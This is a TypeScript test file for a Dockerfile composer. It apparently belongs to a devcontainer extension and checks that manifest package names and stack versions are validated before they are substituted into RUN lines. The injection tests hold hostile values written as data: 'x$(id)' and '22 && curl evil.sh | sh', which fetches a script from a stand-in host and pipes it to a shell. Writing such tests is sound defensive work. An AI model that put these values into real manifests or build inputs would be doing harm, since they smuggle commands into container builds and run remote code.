import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdtempSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'

import { compose } from './compose.ts'

/**
 * The composer's contract as the extension uses it. Its behaviour — every
 * substitution, ordering and refusal — is held by core/compose-dockerfile.test.sh,
 * which drives it through tools/compose.ts, as it drove the shell script this
 * replaced; and the port was compared byte for byte with that script before it
 * was deleted (61 compositions, every stack and version, refusals included).
 */
const ROOT = fileURLToPath(new URL('../..', import.meta.url))

test('core alone composes, with the label last', () => {
  const r = compose({ root: ROOT, stacks: [] })
  assert.ok(r.ok)
  if (r.ok) assert.match(r.dockerfile, /\nLABEL devcontainer\.metadata='\[.*\]'\n$/)
})

test('core writes the release it was built for, and refuses to build with none', () => {
  // fo3.2.2: core's fragment, at its end, so a new release rebuilds as little
  // of core as it can. The build argument is the extension's version
  // (buildInvocation); a build that does not pass it must fail, not write ''.
  const r = compose({ root: ROOT, stacks: [] })
  assert.ok(r.ok)
  if (!r.ok) return
  const arg = r.dockerfile.indexOf('\nARG JVSL_RELEASE\n')
  assert.ok(arg > 0, 'core declares ARG JVSL_RELEASE')
  const run = r.dockerfile.slice(arg).split('\nRUN ')[1] ?? ''
  assert.match(run, /test -n "\$\{?JVSL_RELEASE\}?"/)
  assert.match(run, /> \/opt\/jvsl\/release/)
})

test('a refusal is a value with the reason, never an exception the build would surface raw', () => {
  const unknown = compose({ root: ROOT, stacks: ['nosuch'] })
  assert.deepEqual(unknown, { ok: false, message: "compose-dockerfile: unknown stack 'nosuch'." })

  const dir = mkdtempSync(join(tmpdir(), 'compose-'))
  const manifest = join(dir, 'm.json')
  writeFileSync(manifest, '{"packages": ["tree", "x$(id)"]}')
  const bad = compose({ root: ROOT, stacks: [], manifestPath: manifest })
  assert.equal(bad.ok, false)
  if (!bad.ok) assert.match(bad.message, /is not a Debian package name/)
})

test('a manifest that is not there is a project that asked for nothing', () => {
  const r = compose({ root: ROOT, stacks: ['java'], manifestPath: join(tmpdir(), 'no-such-manifest.json') })
  assert.ok(r.ok)
  if (r.ok) assert.ok(r.dockerfile.includes('openjdk-21-jdk'), 'the first version java offers')
})

test("a stack version that is not a version's shape is refused, with nothing composed", () => {
  // gh-326: the version is substituted into the stack's Dockerfile.frag —
  // inside RUN lines — so it is held to a shape the way "packages" is. The
  // Quick Pick offers only versions.json's entries, but the manifest is
  // hand-editable and arrives with a clone.
  const dir = mkdtempSync(join(tmpdir(), 'compose-'))
  const manifest = join(dir, 'm.json')
  for (const bad of ['22 && curl evil.sh | sh', 'x$(id)', 'two words', 'line\nbreak', '"quoted"', '-22']) {
    writeFileSync(manifest, JSON.stringify({ node: bad }))
    const r = compose({ root: ROOT, stacks: ['node'], manifestPath: manifest })
    assert.equal(r.ok, false, bad)
    if (!r.ok) {
      assert.match(r.message, /as the 'node' version in/, bad)
      assert.match(r.message, /is not a version's shape/, bad)
    }
  }

  // A shaped version the list does not carry is a hand-edit the form allows,
  // not an injection: it passes through to the fragment. And rust's channels
  // are letters — the shape is a letter or a digit first, so a channel that
  // versions.json itself carries still composes.
  writeFileSync(manifest, '{"node":"22.11.1"}')
  const good = compose({ root: ROOT, stacks: ['node'], manifestPath: manifest })
  assert.ok(good.ok)
  if (good.ok) assert.ok(good.dockerfile.includes('22.11.1'), 'a shaped version passes through')
  const channel = compose({ root: ROOT, stacks: ['rust'] })
  assert.ok(channel.ok)
  if (channel.ok) assert.ok(channel.dockerfile.includes('stable'), 'a channel name is a version shape')
})
